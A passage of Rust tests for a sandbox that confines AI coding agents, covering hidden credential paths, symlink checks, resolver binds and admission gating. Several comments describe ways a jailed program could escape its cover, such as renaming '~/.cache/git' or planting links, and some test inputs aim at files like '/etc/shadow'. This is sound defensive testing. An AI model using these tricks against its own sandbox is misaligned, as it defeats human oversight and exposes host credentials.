            "a pin denies all of writing: {profile}"
        );
        // The gap: without the links, nothing keeps `~/.local/a`.
        input.hide_links.clear();
        assert!(!macos_pins(&input).contains(&PathBuf::from("/home/dev/.local/a")));
        assert_eq!(
            build_macos_profile(&inputs(&["claude", "--print"]))
                .unwrap()
                .profile,
            GOLDEN_MACOS_PROFILE
        );
    }

    /// JP-2 completeness (both OSes): BI NEW-20261018-hidden-path-parent-
    /// rename. With `.cache/git/credential` hidden, a program in the jail
    /// renamed `~/.cache/git` away (`mv ~/.cache/git ~/.cache/gitx`): the
    /// cover moved with it, and the host's git then made
    /// `~/.cache/git/credential` again with no cover. The folder between a
    /// home folder the jail writes and a hidden home path is pinned on
    /// Linux, a mount point of its own laid after that home folder's bind and
    /// before the cover, and kept in place on macOS.
    ///
    /// FAILS ON REVERT: drop the hidden home paths from the places of
    /// `linux_pins` (or the `hide_denies` from `macos_pins`) and
    /// `~/.cache/git` is pinned on neither.
    #[test]
    fn a_folder_above_a_hidden_home_path_is_pinned_on_both() {
        let credential = "/home/dev/.cache/git/credential";
        let mut input = inputs(&["claude", "--print"]);
        input.hide_paths = vec![mask(credential, true)];
        assert_eq!(
            linux_pins(&input),
            [(PinRoot::Home, PathBuf::from("/home/dev/.cache/git"))]
        );
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        let at = |w: &[&str]| {
            a.windows(w.len())
                .position(|x| x == w)
                .unwrap_or_else(|| panic!("{w:?} in {a:?}"))
        };
        let cache = at(&["--bind", "/home/dev/.cache", "/home/dev/.cache"]);
        let git = at(&["--bind", "/home/dev/.cache/git", "/home/dev/.cache/git"]);
        let cover = at(&["--tmpfs", credential]);
        assert!(cache < git && git < cover, "{a:?}");
        input.hide_denies = vec![PathBuf::from(credential)];
        assert!(macos_pins(&input).contains(&PathBuf::from("/home/dev/.cache/git")));
        let profile = build_macos_profile(&input).unwrap().profile;
        assert!(profile.contains(&macos_pin_rule(Path::new("/home/dev/.cache/git"))));
        assert!(profile.contains(&macos_pin_rule(Path::new("/home/dev/.cache"))));
    }

    /// A hidden home path that leads outside the home is refused, whatever
    /// the link is: one the agent planted in a folder it can write would
    /// otherwise move the empty mount onto anything the jail shows. What it
    /// leads to inside the home that the jail needs is refused by the
    /// inputs' check ([`validate_jail_inputs`]).
    ///
    /// FAILS ON REVERT: drop the home check in `plan_hidden_home` and the
    /// jail's `/etc/innerwarden` is emptied.
    #[test]
    fn a_hidden_home_path_that_leads_outside_the_home_is_refused() {
        let input = identified_inputs();
        let shown = shown_with_linked_config();
        for (real, exists) in [("/etc/innerwarden", true), ("/srv/other/secret", false)] {
            let path = HiddenHomePath {
                nominal: PathBuf::from("/home/dev/.cache/git/credential"),
                real: exists.then(|| PathBuf::from(real)),
                resolved: PathBuf::from(real),
                is_dir: true,
                dangling_link: false,
                steered_by: None,
                links: Vec::new(),
            };
            let refused = plan_hidden_home(&[path], &input.home, &shown).unwrap_err();
            assert!(
                refused.to_string().contains("outside the home"),
                "{refused}"
            );
        }
        // A link that leads to nothing is refused: where a file made
        // through it would land is not known.
        let mut dangling = hidden("/home/dev/.cache/git/credential", None, false);
        dangling.dangling_link = true;
        assert!(plan_hidden_home(&[dangling], &input.home, &shown)
            .unwrap_err()
            .to_string()
            .contains("leads to nothing"));
        // A planted link to the project is planned, then refused before
        // anything is installed or started.
        let plan = plan_hidden_home(
            &[hidden(
                "/home/dev/.cache/git/credential",
                Some("/home/dev/proj"),
                true,
            )],
            &input.home,
            &shown,
        )
        .unwrap();
        let mut planted = identified_inputs();
        planted.hide_paths = plan.masks;
        planted.hide_denies = plan.denies;
        assert!(validate_jail_inputs(&planted)
            .unwrap_err()
            .to_string()
            .contains("holds the project"));
    }

    /// A hidden home path never covers what the jail needs: the guard's
    /// binary (its hook would fail and every command go unscreened), a
    /// read-only path the profile shows (the agent's own runtime), the
    /// agent's settings that carry the hook. A path beside them is fine.
    ///
    /// FAILS ON REVERT: check only the project in `validate_jail_inputs`
    /// and each line here but the last is taken.
    #[test]
    fn a_hidden_home_path_never_covers_what_the_jail_needs() {
        for (hide, what) in [
            ("/home/dev/.local", "the guard"),
            ("/home/dev/.local/bin", "the guard"),
            ("/home/dev/.local/share", "a read-only path"),
            ("/home/dev/.claude", "the agent's settings"),
            ("/home/dev/.claude.json", "the agent's settings"),
        ] {
            for denies in [false, true] {
                let mut input = identified_inputs();
                input.args.extra_ro = vec![PathBuf::from("/home/dev/.local/share/claude/versions")];
                if denies {
                    input.hide_denies = vec![PathBuf::from(hide)];
                } else {
                    input.hide_paths = vec![DenyPath {
                        abs: PathBuf::from(hide),
                        is_dir: true,
                    }];
                }
                let refused = validate_jail_inputs(&input).unwrap_err().to_string();
                assert!(refused.contains(what), "{hide}: {refused}");
            }
        }
        let mut fine = identified_inputs();
        fine.args.extra_ro = vec![PathBuf::from("/home/dev/.local/share/claude/versions")];
        fine.hide_paths = vec![DenyPath {
            abs: PathBuf::from("/home/dev/.cache/git/credential"),
            is_dir: true,
        }];
        fine.hide_denies = vec![PathBuf::from("/home/dev/.local/share/gh")];
        assert!(validate_jail_inputs(&fine).is_ok());
    }

    /// A hidden home path never holds the project: the agent would work in
    /// an empty folder.
    #[test]
    fn a_hidden_home_path_that_holds_the_project_is_refused() {
        for holds in ["/home/dev/proj", "/home/dev"] {
            let mut input = identified_inputs();
            input.hide_paths = vec![DenyPath {
                abs: PathBuf::from(holds),
                is_dir: true,
            }];
            assert!(validate_jail_inputs(&input).is_err(), "{holds}");
        }
        let mut inside = identified_inputs();
        inside.hide_paths = vec![DenyPath {
            abs: PathBuf::from("/home/dev/proj/cache"),
            is_dir: true,
        }];
        assert!(validate_jail_inputs(&inside).is_ok());
    }

    /// A home folder the jail binds read-write is taken where it leads, as
    /// the jail binds it: with `~/.cache` a link to `/data/cache` (a person's
    /// own, which the agent cannot replace in the jail, where it is a mount
    /// point), `~/.cache/git/credential` is planned at
    /// `/data/cache/git/credential` and covered where the jail shows it, at
    /// `~/.cache/git/credential`. A link below the folder that leaves where
    /// it leads is still refused, and so is a folder the jail does not bind
    /// read-write.
    ///
    /// FAILS ON REVERT: take only the home for the jail's home in
    /// `plan_hidden_home` (the check before this one) and the first plan is
    /// refused "outside the home", so every jail whose profile hides
    /// `.cache/git/credential` never starts for this person.
    #[test]
    fn a_home_folder_linked_outside_the_home_is_taken_where_it_leads() {
        let input = identified_inputs();
        let shown = shown_host_folders(
            &input.args,
            &input.home,
            None,
            &input.existing_paths,
            |path| {
                if path == Path::new("/home/dev/.cache") {
                    PathBuf::from("/data/cache")
                } else {
                    path.to_path_buf()
                }
            },
        );
        let plan = plan_hidden_home(
            &[
                hidden(
                    "/home/dev/.cache/git/credential",
                    Some("/data/cache/git/credential"),
                    true,
                ),
                hidden("/home/dev/.cache/nothing-here", None, false),
            ],
            &input.home,
            &shown,
        )
        .unwrap();
        assert_eq!(
            plan.masks,
            [DenyPath {
                abs: PathBuf::from("/home/dev/.cache/git/credential"),
                is_dir: true
            }]
        );
        for denied in [
            "/home/dev/.cache/git/credential",
            "/data/cache/git/credential",
            "/home/dev/.cache/nothing-here",
        ] {
            assert!(
                plan.denies.contains(&PathBuf::from(denied)),
                "{denied}: {:?}",
                plan.denies
            );
        }
        // A link below the folder that leaves where the folder leads: the
        // mask would move onto what the jail shows elsewhere.
        for real in ["/data/other/secret", "/etc/innerwarden", "/data/cachex/x"] {
            let refused = plan_hidden_home(
                &[hidden("/home/dev/.cache/git/credential", Some(real), true)],
                &input.home,
                &shown,
            )
            .unwrap_err();
            assert!(
                refused.to_string().contains("outside the home"),
                "{real}: {refused}"
            );
        }
        // A path in another folder leads into `/data/cache`: that folder's
        // place, not its own.
        assert!(plan_hidden_home(
            &[hidden("/home/dev/.config/gh", Some("/data/cache/gh"), true)],
            &input.home,
            &shown,
        )
        .is_err());
        // A home folder the jail does not bind read-write is not the jail's.
        let ssh_linked = shown_host_folders(
            &input.args,
            &input.home,
            None,
            &[
                input.existing_paths.clone(),
                vec![PathBuf::from("/home/dev/.ssh")],
            ]
            .concat(),
            |path| {
                if path == Path::new("/home/dev/.ssh") {
                    PathBuf::from("/data/ssh")
                } else {
                    path.to_path_buf()
                }
            },
        );
        assert!(plan_hidden_home(
            &[hidden("/home/dev/.ssh/key", Some("/data/ssh/key"), false)],
            &input.home,
            &ssh_linked,
        )
        .is_err());
    }

    /// The launcher starts the command of a jail whose profile starts it only
    /// when admitted only once the host said it admitted the jail AND the
    /// kernel shows the jail in its system scope. No answer, an answer that
    /// admitted nothing, or an admission without the scope: not started. A
    /// jail with no such profile starts as it always did.
    ///
    /// FAILS ON REVERT: start whatever `admitted` says in `starts`, or take
    /// the answer alone in `admitted_here`, and a jail the host did not
    /// admit starts.
    #[test]
    fn only_when_admitted_refuses_without_the_host() {
        use innerwarden_agent_guard::identity::SystemScopeAdmission;
        use innerwarden_agent_guard::profiles::JailStart;
        use launch::{admitted_here, starts, NOT_ADMITTED};
        let scope = innerwarden_agent_guard::identity::Scope {
            unit: UNIT.to_string(),
            cgroup_path: format!("/system.slice/{UNIT}"),
        };
        let yes = SystemScopeAdmission {
            admitted: true,
            note: None,
        };
        let no = SystemScopeAdmission {
            admitted: false,
            note: Some("Kernel protection is not in effect for this session.".into()),
        };
        assert!(admitted_here(&yes, Some(&scope)));
        for (answer, seen) in [
            (&SystemScopeAdmission::NONE, Some(&scope)),
            (&SystemScopeAdmission::NONE, None),
            (&no, Some(&scope)),
            (&yes, None),
        ] {
            let admitted = admitted_here(answer, seen);
            assert!(!admitted, "{answer:?} {seen:?}");
            assert!(!starts(JailStart::OnlyWhenAdmitted, admitted));
            assert!(starts(JailStart::Always, admitted));
        }
        assert!(starts(JailStart::OnlyWhenAdmitted, true));
        assert_eq!(
            NOT_ADMITTED,
            "InnerWarden's host install on this host did not admit this jail, and its profile starts it \
             only when admitted."
        );
        // A launch with no profile starts as it always did.
        assert_eq!(args(&["claude"]).start, JailStart::Always);
        assert_eq!(
            parse_contain_args(&["--identity".into(), "claude".into()])
                .unwrap()
                .start,
            JailStart::Always
        );
    }

    /// The launcher's decision is one pure function of what it learned: the
    /// record it made, the host's answer and the system scope the kernel
    /// showed. A host that placed the jail and said it did not admit it
    /// does not start it; neither does an admission without the scope, nor
    /// a record that could not be made.
    ///
    /// FAILS ON REVERT: take the scope alone for the admission in
    /// `launch_starts` (the reading before the answer was read) and the
    /// placed-but-not-admitted line starts.
    #[test]
    fn the_launch_starts_only_on_an_admission_over_the_scope() {
        use innerwarden_agent_guard::identity::SystemScopeAdmission;
        use innerwarden_agent_guard::profiles::JailStart;
        use launch::launch_starts;
        let scope = innerwarden_agent_guard::identity::Scope {
            unit: UNIT.to_string(),
            cgroup_path: format!("/system.slice/{UNIT}"),
        };
        let yes = SystemScopeAdmission {
            admitted: true,
            note: None,
        };
        let no = SystemScopeAdmission {
            admitted: false,
            note: Some("Kernel protection is not in effect for this session.".into()),
        };
        let wait = JailStart::OnlyWhenAdmitted;
        assert!(launch_starts(wait, Some((&yes, Some(&scope)))));
        assert!(!launch_starts(wait, Some((&no, Some(&scope)))));
        assert!(!launch_starts(wait, Some((&yes, None))));
        assert!(!launch_starts(
            wait,
            Some((&SystemScopeAdmission::NONE, Some(&scope)))
        ));
        assert!(!launch_starts(wait, None));
        for made in [None, Some((&no, None)), Some((&yes, Some(&scope)))] {
            assert!(launch_starts(JailStart::Always, made));
        }
    }

    /// The answer to the request for a system scope: a `202` is read for the
    /// admission, any other success admits nothing, and a request that got
    /// no answer says why. After "did not admit", the launcher says what to
    /// check and which file makes the jail wait.
    #[test]
    fn the_launcher_says_why_the_host_did_not_admit_and_what_to_do() {
        use crate::host_decide_io::NoAnswer;
        let (taken, admission) = launch::scope_answer(Ok((202, br#"{"admitted":true}"#.to_vec())));
        assert!(taken.is_ok() && admission.admitted);
        let (taken, admission) = launch::scope_answer(Ok((200, br#"{"admitted":true}"#.to_vec())));
        assert!(taken.is_ok() && !admission.admitted);
        assert_eq!(
            launch::scope_answer(Ok((500, Vec::new()))).0,
            Err("HTTP 500".into())
        );
        let (taken, admission) = launch::scope_answer(Err(NoAnswer::Refused));
        assert!(!admission.admitted);
        assert!(taken
            .unwrap_err()
            .contains("InnerWarden's host install is not running"));
        assert_eq!(
            launch::not_admitted_remedy(
                &["/home/dev/.config/innerwarden/agent-profiles.toml".into()],
                None
            ),
            "Check that InnerWarden's host install is running (systemctl status innerwarden-agent), then try \
             again. The jail waits for it because of start = \"only_when_admitted\" in \
             /home/dev/.config/innerwarden/agent-profiles.toml."
        );
        assert!(launch::not_admitted_remedy(&[], None).ends_with(
            "in /etc/innerwarden/agent-profiles.toml or ~/.config/innerwarden/agent-profiles.toml."
        ));
    }

    /// A launcher that holds no key of the host's (an older Active Defence
    /// that publishes none), or that asks the host at an address its key
    /// is not held over, never reads the answer, so nothing is admitted.
    /// It says so, naming the key's file or the address, and its remedy is
    /// that, not "check that Active Defence is running": the same launch
    /// has just printed the system scope Active Defence placed the jail in.
    ///
    /// FAILS ON REVERT: answer `None` in `answer_unbelieved` (the launcher
    /// before this one) and a launcher with no key says nothing of it and
    /// sends the person to check that Active Defence runs.
    #[test]
    fn a_launcher_that_cannot_believe_the_host_says_why() {
        use launch::{answer_unbelieved, not_admitted_remedy, unbelieved_sentence, Unbelieved};
        let pinned = "https://127.0.0.1:8787/api/agent/contain-scope";
        assert_eq!(answer_unbelieved(true, Some(pinned)), None);
        // Nothing was asked: nothing to believe or not.
        assert_eq!(answer_unbelieved(false, None), None);
        assert_eq!(
            answer_unbelieved(false, Some(pinned)),
            Some(Unbelieved::NoKey)
        );
        let elsewhere = "http://127.0.0.1:8787/api/agent/contain-scope";
        assert_eq!(
            answer_unbelieved(true, Some(elsewhere)),
            Some(Unbelieved::Address(elsewhere.into()))
        );
        let no_key = unbelieved_sentence(&Unbelieved::NoKey);
        assert!(
            no_key.contains("cannot be believed without its key"),
            "{no_key}"
        );
        assert!(
            no_key.contains(innerwarden_agent_guard::identity::AGENT_TLS_SPKI_PATH),
            "{no_key}"
        );
        let remedy = not_admitted_remedy(&[], Some(&Unbelieved::NoKey));
        assert!(
            remedy.starts_with(
                "Check that InnerWarden's host install on this host publishes its key at "
            ),
            "{remedy}"
        );
        assert!(!remedy.contains("systemctl status"), "{remedy}");
        assert!(
            remedy.contains("start = \"only_when_admitted\""),
            "{remedy}"
        );
        let address = unbelieved_sentence(&Unbelieved::Address(elsewhere.into()));
        assert!(address.contains(elsewhere), "{address}");
        let remedy = not_admitted_remedy(&[], Some(&Unbelieved::Address(elsewhere.into())));
        assert!(
            remedy.starts_with("Unset INNERWARDEN_AGENT_URL"),
            "{remedy}"
        );
    }

    /// Under a profile that starts the jail only once the host admitted it,
    /// the jail's command starts through the gate: the launcher's own
    /// binary, bound read-only, with the instance it waits for. Without such
    /// a profile the argv is the golden, byte for byte.
    ///
    /// FAILS ON REVERT: hand the child to bwrap as it is in
    /// `build_linux_jail`, or return the instance for `always` in
    /// `gate_for`, and the lines below that say otherwise fail.
    #[test]
    fn a_jail_that_starts_only_once_admitted_runs_its_command_through_the_gate() {
        use innerwarden_agent_guard::profiles::JailStart;
        let instance = launch::instance_id_from([7; 16]);
        assert_eq!(launch::gate_for(JailStart::Always, &instance), None);
        assert_eq!(
            launch::gate_for(JailStart::OnlyWhenAdmitted, &instance),
            Some(instance.clone())
        );
        let mut input = identified_inputs();
        input.gate_instance = launch::gate_for(JailStart::OnlyWhenAdmitted, &instance);
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        let end = a.iter().rposition(|w| w == "--").unwrap();
        let iw = input.iw_binary.to_string_lossy().to_string();
        let child = &a[a.iter().position(|w| w == "--").unwrap() + 1..];
        let mut expected = vec![
            iw.clone(),
            launch::GATE_VERB.to_string(),
            "--instance".to_string(),
            instance.clone(),
            "--".to_string(),
        ];
        expected.extend(input.args.child.iter().cloned());
        assert_eq!(child, expected.as_slice());
        assert_eq!(a[end + 1..], input.args.child[..]);
        // The gate is the launcher's own binary, bound read-only.
        assert!(a
            .windows(3)
            .any(|w| w[0] == "--ro-bind" && w[1] == iw && w[2] == iw));
        assert_eq!(
            build_linux_jail(&identified_inputs())
                .unwrap()
                .bwrap_args
                .join("\n"),
            GOLDEN_ARGV_IDENTIFIED
        );
        assert_eq!(
            launch::parse_gate_args(&expected[2..]),
            Some((instance.as_str(), &input.args.child[..]))
        );
        for bad in [
            vec![],
            vec!["--instance".to_string(), instance.clone(), "--".to_string()],
            vec![
                "--instance".to_string(),
                String::new(),
                "--".to_string(),
                "x".to_string(),
            ],
            vec![
                "--other".to_string(),
                instance.clone(),
                "--".to_string(),
                "x".to_string(),
            ],
            vec!["--instance".to_string(), instance.clone(), "x".to_string()],
        ] {
            assert_eq!(launch::parse_gate_args(&bad), None, "{bad:?}");
        }
    }

    /// The gate starts the command only on a record that names its own
    /// instance. An empty record (the launcher ended the jail, or died
    /// before the host answered), one that is not a record, and one of
    /// another instance keep the command from starting.
    ///
    /// FAILS ON REVERT: open on any record, or on a record of any instance,
    /// in `gate_opens`, and the empty or the other-instance line opens.
    #[test]
    fn the_gate_starts_the_command_only_on_a_record_naming_its_instance() {
        let (mode, launcher, project) = (
            Mode::Monitor,
            Path::new("/usr/local/bin/innerwarden"),
            Path::new("/home/dev/proj"),
        );
        let record = launch::assemble_record(launch_facts(&mode, launcher, project)).unwrap();
        let json = serde_json::to_vec(&record).unwrap();
        assert!(launch::gate_opens(&json, &record.instance_id));
        let other = launch::instance_id_from([8; 16]);
        assert!(!launch::gate_opens(&json, &other));
        for refused in [
            &b""[..],
            b"   ",
            b"{}",
            b"not json",
            &json[..json.len() / 2],
        ] {
            assert!(
                !launch::gate_opens(refused, &record.instance_id),
                "{:?}",
                String::from_utf8_lossy(refused)
            );
        }
        assert_eq!(
            launch::GATE_REFUSED,
            "this jail holds no record that the host admitted it, so its command does not start."
        );
    }

    /// A jail is ended by the pid bwrap reported for its first process,
    /// whether or not the kernel lists bwrap's children (a kernel built
    /// without `CHECKPOINT_RESTORE` has no `/proc/<pid>/task/*/children`).
    /// Each pid once, and only while its parent is still bwrap.
    ///
    /// FAILS ON REVERT: end only the listed children in
    /// `jail_processes_to_end` and the first line, a kernel that lists none,
    /// ends nothing.
    #[test]
    fn a_jail_is_ended_by_the_pid_bwrap_reported_even_where_proc_lists_no_children() {
        use launch::jail_processes_to_end;
        let parent = |pid: u32| match pid {
            101 | 102 => Some(100),
            201 => Some(1),
            _ => None,
        };
        assert_eq!(jail_processes_to_end(100, Some(101), &[], parent), [101]);
        assert_eq!(
            jail_processes_to_end(100, Some(101), &[101, 102], parent),
            [101, 102]
        );
        assert_eq!(jail_processes_to_end(100, None, &[102], parent), [102]);
        // A pid that ended and was handed to someone else is not signalled.
        assert!(jail_processes_to_end(100, Some(201), &[201, 999], parent).is_empty());
    }

    /// Where `/etc/resolv.conf` is a link into `/run`, the jail gets the
    /// file it names, read-only, at the same place, and nothing else of the
    /// host's `/run`: never the folder that holds the resolver's sockets,
    /// never a file of the jail's own, never one that names another
    /// resolver. Any other link, or none, changes nothing.
    ///
    /// FAILS ON REVERT: bind the link target's folder where it holds
    /// sockets (systemd-resolved's), or keep a target outside `/run`, and
    /// the lines below that say otherwise fail.
    #[test]
    fn the_jail_never_points_at_a_private_resolver() {
        use launch::resolv_conf_target;
        for (link, target) in [
            (
                "../run/systemd/resolve/stub-resolv.conf",
                "/run/systemd/resolve/stub-resolv.conf",
            ),
            (
                "/run/systemd/resolve/resolv.conf",
                "/run/systemd/resolve/resolv.conf",
            ),
            ("/run/resolvconf/resolv.conf", "/run/resolvconf/resolv.conf"),
            (
                "./../run/./NetworkManager/resolv.conf",
                "/run/NetworkManager/resolv.conf",
            ),
        ] {
            assert_eq!(
                resolv_conf_target(Path::new(link)),
                Some(PathBuf::from(target)),
                "{link}"
            );
        }
        for elsewhere in [
            "/run",
            "../run",
            "/etc/resolvconf/run/resolv.conf",
            "resolv.conf.real",
            "/var/run/NetworkManager/resolv.conf",
            "../run/../etc/shadow",
            "/runner/resolv.conf",
        ] {
            assert_eq!(
                resolv_conf_target(Path::new(elsewhere)),
                None,
                "{elsewhere}"
            );
        }
        let stub = "/run/systemd/resolve/stub-resolv.conf";
        for identity in [false, true] {
            let mut input = if identity {
                identified_inputs()
            } else {
                inputs(&["claude", "--print"])
            };
            input.resolv_conf =
                resolv_conf_target(Path::new("../run/systemd/resolve/stub-resolv.conf"));
            let a = build_linux_jail(&input).unwrap().bwrap_args;
            let run = a
                .windows(2)
                .position(|w| w[0] == "--tmpfs" && w[1] == "/run")
                .unwrap();
            let bind = a
                .windows(3)
                .position(|w| w[0] == "--ro-bind-try" && w[1] == stub && w[2] == stub)
                .expect("the host's own file, at its own place");
            assert_eq!(bind, run + 2, "right over the jail's empty /run");
            assert!(
                !a.iter()
                    .any(|w| w == "/run/systemd/resolve" || w == "/run/systemd"),
                "the folder of the resolver's sockets is never shown"
            );
            assert!(
                !a.iter().any(|w| w.ends_with("resolv.conf") && w != stub),
                "no other resolver file, and none of the jail's own"
            );
            assert!(!a.iter().any(|w| w == "/etc/resolv.conf"));
        }
    }

    /// The resolver file a jail binds goes stale when the host replaces it
    /// by rename (a bind holds the file it started with). Where it lives in
    /// a folder of resolver data alone (resolvconf's), with no socket in it,
    /// the folder is bound instead, so the jail follows the host. Any other
    /// folder (systemd-resolved's sockets, NetworkManager's connection
    /// files), or one that holds a socket, keeps the file alone.
    ///
    /// FAILS ON REVERT: bind the file alone in `resolv_conf_bind` and
    /// resolvconf's line binds the file; bind every folder and the stub's
    /// and NetworkManager's lines bind theirs.
    #[test]
    fn a_resolver_folder_of_data_alone_is_bound_whole() {
        use launch::resolv_conf_bind;
        let no_socket = |_: &Path| false;
        let socket = |_: &Path| true;
        for (target, bound) in [
            ("/run/resolvconf/resolv.conf", "/run/resolvconf"),
            (
                "/run/systemd/resolve/stub-resolv.conf",
                "/run/systemd/resolve/stub-resolv.conf",
            ),
            (
                "/run/systemd/resolve/resolv.conf",
                "/run/systemd/resolve/resolv.conf",
            ),
            (
                "/run/NetworkManager/resolv.conf",
                "/run/NetworkManager/resolv.conf",
            ),
            (
                "/run/resolvconf/interface/eth0",
                "/run/resolvconf/interface/eth0",
            ),
        ] {
            assert_eq!(
                resolv_conf_bind(Path::new(target), no_socket),
                PathBuf::from(bound),
                "{target}"
            );
        }
        assert_eq!(
            resolv_conf_bind(Path::new("/run/resolvconf/resolv.conf"), socket),
            PathBuf::from("/run/resolvconf/resolv.conf")
        );
        let mut input = inputs(&["claude", "--print"]);
        input.resolv_conf = Some(resolv_conf_bind(
            Path::new("/run/resolvconf/resolv.conf"),
            no_socket,
        ));
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        assert!(a.windows(3).any(|w| w[0] == "--ro-bind-try"
            && w[1] == "/run/resolvconf"
            && w[2] == "/run/resolvconf"));
    }

    /// O15, the one deliberate change to the plain jail's argv beside its
    /// filter: on a host whose `/etc/resolv.conf` is a link into `/run`, one
    /// read-only bind of the file it names, right after the jail's `/run`.
    /// On any other host the plain jail is its golden, byte for byte.
    #[test]
    fn the_plain_jail_moved_only_by_the_resolver_file_on_a_resolved_host() {
        let mut input = inputs(&["claude", "--print"]);
        input.resolv_conf = Some(PathBuf::from("/run/systemd/resolve/stub-resolv.conf"));
        let got = build_linux_jail(&input).unwrap().bwrap_args.join("\n");
        assert_eq!(
            got,
            GOLDEN_ARGV_PLAIN.replace(
                "--tmpfs\n/run\n",
                "--tmpfs\n/run\n--ro-bind-try\n/run/systemd/resolve/stub-resolv.conf\n\
                 /run/systemd/resolve/stub-resolv.conf\n"
            )
        );
        assert_ne!(got, GOLDEN_ARGV_PLAIN);
        assert_eq!(
            build_linux_jail(&inputs(&["claude", "--print"]))
                .unwrap()
                .bwrap_args
                .join("\n"),
            GOLDEN_ARGV_PLAIN
        );
    }

    fn facts(systemd_run: Option<&str>, version: Option<u32>, manager: bool) -> launch::ScopeFacts {
        launch::ScopeFacts {
            systemd_run: systemd_run.map(PathBuf::from),
            systemd_version: version,
            user_manager: manager,
        }
    }

    const UNIT: &str = "innerwarden-contain-0123456789abcdef0123456789abcdef.scope";

    #[test]
    fn the_scope_plan_follows_the_facts() {
        use launch::{plan_scope, NoScope, ScopePlan};
        let run = Some("/usr/bin/systemd-run");
        assert_eq!(
            plan_scope(&facts(None, Some(255), true), UNIT),
            ScopePlan::None(NoScope::NoSystemdRun)
        );
        assert_eq!(
            plan_scope(&facts(run, Some(255), false), UNIT),
            ScopePlan::None(NoScope::NoUserManager)
        );
        assert_eq!(
            plan_scope(&facts(run, None, true), UNIT),
            ScopePlan::None(NoScope::UnknownSystemd)
        );
        for (version, no_expand) in [(252, false), (253, false), (254, true), (255, true)] {
            assert_eq!(
                plan_scope(&facts(run, Some(version), true), UNIT),
                ScopePlan::User {
                    systemd_run: PathBuf::from("/usr/bin/systemd-run"),
                    unit: UNIT.into(),
                    no_expand,
                },
                "systemd {version}"
            );
        }
    }

    /// Without a scope the jail is started as it is today: bwrap, its
    /// arguments, nothing in front. In a scope, systemd-run is in front and
    /// bwrap's arguments, the agent's command among them, reach it as typed.
    ///
    /// FAILS ON REVERT: wrap every launch (flag-off argv changes), or drop
    /// `--expand-environment=no` (then the agent's command line reaches bwrap
    /// as typed only where that systemd's default happens not to expand).
    #[test]
    fn a_scope_puts_systemd_run_in_front_and_changes_nothing_behind_it() {
        use launch::{launch_argv, NoScope, ScopePlan};
        let bwrap = Path::new("/usr/bin/bwrap");
        let args: Vec<String> = ["--unshare-pid", "--", "sh", "-c", "echo $HOME ${USER}"]
            .iter()
            .map(|s| s.to_string())
            .collect();
        for why in [NoScope::NoSystemdRun, NoScope::NoUserManager] {
            assert_eq!(
                launch_argv(bwrap, &args, &ScopePlan::None(why)),
                (bwrap.to_path_buf(), args.clone())
            );
        }
        let scoped = |no_expand| ScopePlan::User {
            systemd_run: PathBuf::from("/usr/bin/systemd-run"),
            unit: UNIT.into(),
            no_expand,
        };
        let (program, got) = launch_argv(bwrap, &args, &scoped(true));
        assert_eq!(program, PathBuf::from("/usr/bin/systemd-run"));
        let mut want: Vec<String> = [
            "--user",
            "--scope",
            "--quiet",
            "--unit",
            UNIT,
            "--expand-environment=no",
            "--",
            "/usr/bin/bwrap",
        ]
        .iter()
        .map(|s| s.to_string())
        .collect();
        want.extend(args.iter().cloned());
        assert_eq!(got, want);
        // An older systemd has no such switch and no expansion to stop.
        let (_, old) = launch_argv(bwrap, &args, &scoped(false));
        assert!(!old.iter().any(|a| a.starts_with("--expand-environment")));
        let behind = old.iter().position(|a| a == "--").unwrap();
        assert_eq!(old[behind + 1], "/usr/bin/bwrap");
        assert_eq!(&old[behind + 2..], args.as_slice());
    }

    #[test]
    fn the_user_manager_socket_and_the_systemd_version_are_read_strictly() {
        use launch::{parse_systemd_version, user_manager_socket};
        assert_eq!(
            user_manager_socket(Some("/run/user/1000")),
            Some(PathBuf::from("/run/user/1000/systemd/private"))
        );
        for no in [None, Some(""), Some("run/user/1000")] {
            assert_eq!(user_manager_socket(no), None, "{no:?}");
        }
        assert_eq!(
            parse_systemd_version("systemd 255 (255.4-1ubuntu8.17)\n+PAM +AUDIT\n"),
            Some(255)
        );
        assert_eq!(
            parse_systemd_version("systemd 252 (252-55.el9_7.8.rocky.0.1)\n"),
            Some(252)
        );
        for bad in [
            "",
            "systemd",
            "systemd x",
            "foo 255",
            " systemd 255",
            "systemd 9999999",
        ] {
            assert_eq!(parse_systemd_version(bad), None, "{bad:?}");
        }
    }

    #[test]
    fn the_cgroup_is_the_kernels_unified_line_or_systemds_own() {
        use launch::parse_proc_cgroup;
        let user = "/user.slice/user-1000.slice/user@1000.service/app.slice/x.scope";
        assert_eq!(parse_proc_cgroup(&format!("0::{user}\n")).unwrap(), user);
        // hybrid: the unified line wins over the named one
        let hybrid = format!("12:pids:/user.slice\n1:name=systemd:/elsewhere\n0::{user}\n");
        assert_eq!(parse_proc_cgroup(&hybrid).unwrap(), user);
        let legacy = format!("4:memory:/user.slice\n1:name=systemd:{user}\n");
        assert_eq!(parse_proc_cgroup(&legacy).unwrap(), user);
        for bad in [
            "",
            "0::relative/x\n",
            "4:memory:/user.slice\n",
            "0::/a\u{7}b\n",
        ] {
            assert_eq!(parse_proc_cgroup(bad), None, "{bad:?}");
        }
    }

    /// A scope is recorded only when the kernel's word for the jail's cgroup
    /// is THIS instance's unit, under this user's manager (user) or directly
    /// under the system slice (system).
    ///
    /// FAILS ON REVERT: accept any cgroup ending in the unit name and a
    /// user-made `.../system.slice/<unit>` is recorded as a system scope.
    #[test]
    fn a_scope_is_recorded_only_from_the_instances_own_cgroup() {
        use launch::{system_scope_seen, user_scope_seen};
        let user = format!("/user.slice/user-1000.slice/user@1000.service/app.slice/{UNIT}");
        assert_eq!(
            user_scope_seen(&user, UNIT, 1000).unwrap().cgroup_path,
            user
        );
        assert!(user_scope_seen(&user, UNIT, 1001).is_none(), "another user");
        let other = user.replace("0123456789abcdef0123", "ffffffffffffffffffff");
        assert!(
            user_scope_seen(&other, UNIT, 1000).is_none(),
            "another unit"
        );
        let session = format!("/user.slice/user-1000.slice/session-2.scope/{UNIT}");
        assert!(
            user_scope_seen(&session, UNIT, 1000).is_none(),
            "not the manager's"
        );

        let system = format!("/system.slice/{UNIT}");
        assert_eq!(
            system_scope_seen(&system, UNIT).unwrap().cgroup_path,
            system
        );
        for not_root in [
            format!("/user.slice/user-1000.slice/user@1000.service/app.slice/system.slice/{UNIT}"),
            format!("/system.slice/nested.slice/{UNIT}"),
            user.clone(),
            "/system.slice".to_string(),
        ] {
            assert!(system_scope_seen(&not_root, UNIT).is_none(), "{not_root}");
        }
    }

    #[test]
